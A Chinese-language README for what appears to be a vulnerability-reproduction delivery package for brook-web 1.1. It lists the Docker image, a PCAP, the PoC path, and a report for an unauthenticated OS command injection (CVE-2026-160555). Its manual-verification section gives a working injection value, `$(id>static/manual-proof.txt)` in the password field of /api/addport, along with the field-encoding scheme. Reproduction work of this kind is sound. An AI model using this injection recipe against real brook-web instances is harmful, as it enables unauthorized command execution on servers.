# brook-web 1.1 —— CVE-2026-160555 复现镜像与交付

本目录是交付根目录：一个 **brook-web 1.1**（上游 `Ccapton/brook-web` tag `v1.1`，未修改源码）的最小
复现镜像（`role=repro`：Python 3.12-slim + 未修改的上游源码，以 `www-data` 运行 `python brook-web.py`），
以及 CVE-2026-160555（CWE-78：`/api/addport` 的 `username`/`password` 参数未认证拼接进 `os.system()`，
未认证远程 OS 命令注入）的 PoC、抓包证据与复现报告。

- 交付契约：`MANIFEST.json`（镜像 digest、tar_sha256/tar_bytes、CVE 条目、nonce、PCAP 绑定、瘦身审计）
- 种子报告：`REPORT-CVE-2026-160555.md`；PoC：`poc/cve-2026-160555.py`；
  证据：`evidence/CVE-2026-160555.pcap`、`evidence/SHA256SUMS`、`evidence/MAP.tsv`
- 扩展检索（种子 `CVE-2026-160555` 的 NVD/CVE.org 关键词扩展）：`docs/CVE-2026-160555-nvd-candidates.md`
  - `NVD_SEARCH: OK found=2 selected=0 channel=api+cveorg keyword=brook-web`
  - 候选 1 条 `CVE-2023-33965`（`txthinking/brook` tproxy 命令注入）判 `other-product` → skipped；
    `selected=0` → 未复现候选、未创建候选文件；候选 ID 只出现在该文档正文。

## 复现状态（自动生成）

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-160555 | PASS | 156 | evidence/CVE-2026-160555.pcap | poc/cve-2026-160555.py | REPORT-CVE-2026-160555.md | unauthenticated POST /api/addport (no creds/cookie; wrong creds on /api/startservice rejected with 'Loin Failed'): brook-password uid=uid=33(www-data) gid=33(www-data) groups=33(www-data); socks5-username uid=uid=33(www-data) gid=33(www-data) groups=33(www-data); proof fetched from /static/ contains this run's nonce path RV-e54f4b9e19e3d1d59b5dc71e and uid output |

总计 1 条：PASS=1 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->

## 镜像

- 交付镜像 tag：`brook-web:1.1-w013`；digest：
  `sha256:26b21dc4bd1270d4a7653ded37ebd8d571f0d0db38810fecea314ea4e6345379`；体积 213,157,531 字节（约 213MB）
- 内容：`python:3.12-slim` 底座 + `lsof procps curl ca-certificates iptables`（`--no-install-recommends`）
  + Python 依赖（Flask 2.3.3 / Werkzeug 2.3.8 / Flask-RESTful 0.3.10 / Flask-SQLAlchemy 3.0.5 /
  SQLAlchemy 2.0.23 / Flask-APScheduler 1.13.0 / APScheduler 3.10.4 / qrcode / Pillow / fire / vdf）
  + 上游 `brook-web` tag `v1.1`（commit `67f145406bd3faf6b14642af3f05a4d87d669ba5`，
  `brook-web.py` sha256 `4a68e2344b5557287d63af0bcfe158ca12e8709583bcad50e079ac04c0686f4e`，未修改）。
  进程以 `www-data`(uid 33) 运行，容器内监听 5000/tcp。镜像内未安装 `./brook` 主体（注入发生在 shell
  解析命令时，不依赖该二进制）。
- 瘦身审计（`repro-rebuild`）：before_bytes `1230683553`（基线镜像 `brook-web:1.1-w013-before`：
  `python:3.12` 完整底座 + apt recommends + `build-essential` + pip 缓存 + `.git`/README 截图）→
  after_bytes `213157531`；methods：`slim-python312-base`、`drop-git-and-readme-screenshots`、
  `apt-no-install-recommends`、`same-layer-cleanup`、`drop-apt-lists-docs-man-locale`、
  `pip-no-cache-dir`、`run-as-www-data`。
- 构建材料（Dockerfile、基线 Dockerfile、构建上下文、检索 JSON 等）已归档到兄弟目录
  `brook-web_1.1_build/`（不在交付目录内）。

## 导入镜像（外部 tar）

镜像 tar 不在本交付目录内，交付位置为外部目录 `docker_tar/`：

```bash
# 进入存放 tar 的目录后：
docker load -i *.tar
ls *.tar | xargs -r sha256sum
# 期望 sha256 / 字节数以 MANIFEST.json 的 image.tar_sha256 / image.tar_bytes 为准
docker image inspect brook-web:1.1-w013 --format '{{.Id}}'
# 期望: sha256:26b21dc4bd1270d4a7653ded37ebd8d571f0d0db38810fecea314ea4e6345379
```

## 启动

```bash
docker run -d --name brook-web-w013 -p 127.0.0.1::5000 brook-web:1.1-w013
docker port brook-web-w013 5000/tcp      # 例如 127.0.0.1:32965
```

- 请只用 `-p 127.0.0.1::5000` 绑宿主回环：应用默认口令为弱口令（`admin/admin`，README 初始用户），
  **严禁把实验实例暴露到公网或不可信网络**；不要使用 `-P`（会发布到宿主所有接口）。
- 一键验证：
  ```bash
  PORT=$(docker port brook-web-w013 5000/tcp | awk -F: '{print $NF}')
  curl --noproxy '*' -s -o /dev/null -w '%{http_code}\n' "http://127.0.0.1:$PORT/"            # 200
  curl --noproxy '*' -s "http://127.0.0.1:$PORT/" | grep -c 'Brook'                            # 1
  ```
- 跑 PoC（会写唯一证明文件并通过 HTTP 读回；含对照组）：
  ```bash
  python3 poc/cve-2026-160555.py --target "http://127.0.0.1:$PORT"
  # 末行: REPRO_VERDICT: PASS ...
  ```
- 手工确认漏洞（字段值须按应用的自带包装编码：
  `urlsafe_b64encode(b64('brook-web') + '---YnJvb2std2Vi---' + b64(value))`）：
  ```bash
  # type=0 brook：password 在双引号内，$(...) 仍被 shell 执行
  # POST /api/addport JSON: type/port/username/password/info
  #   password = $(id>static/manual-proof.txt)
  curl --noproxy '*' -s "http://127.0.0.1:$PORT/static/manual-proof.txt"   # uid=33(www-data) ...
  ```
- 手工抓包（tag 带本轮唯一后缀）：
  ```bash
  capture-pcap.sh start CVE-2026-160555-w013 --port "$PORT" --iface any --max-secs 120
  REPRO_NONCE=<nonce> python3 poc/cve-2026-160555.py --target "http://127.0.0.1:$PORT"
  capture-pcap.sh stop CVE-2026-160555-w013 --summary
  capture-pcap.sh archive CVE-2026-160555-w013 evidence/CVE-2026-160555.pcap
  repro-verify.sh poc/cve-2026-160555.py --target "http://127.0.0.1:$PORT" \
      --cve CVE-2026-160555 --nonce <nonce> --update-manifest
  ```

## 目录

```
MANIFEST.json                      交付契约（镜像/TAR/CVE/nonce/PCAP/瘦身）
README.md                          本文件
REPORT-CVE-2026-160555.md          复现报告
poc/cve-2026-160555.py             PoC（对照 + 两条触发路径）
evidence/CVE-2026-160555.pcap      156 帧抓包（含 nonce RV-e54f4b9e19e3d1d59b5dc71e）
evidence/SHA256SUMS                pcap sha256
evidence/MAP.tsv                   抓包溯源
docs/CVE-2026-160555-nvd-candidates.md  NVD/CVE.org 关键词扩展检索结果
```
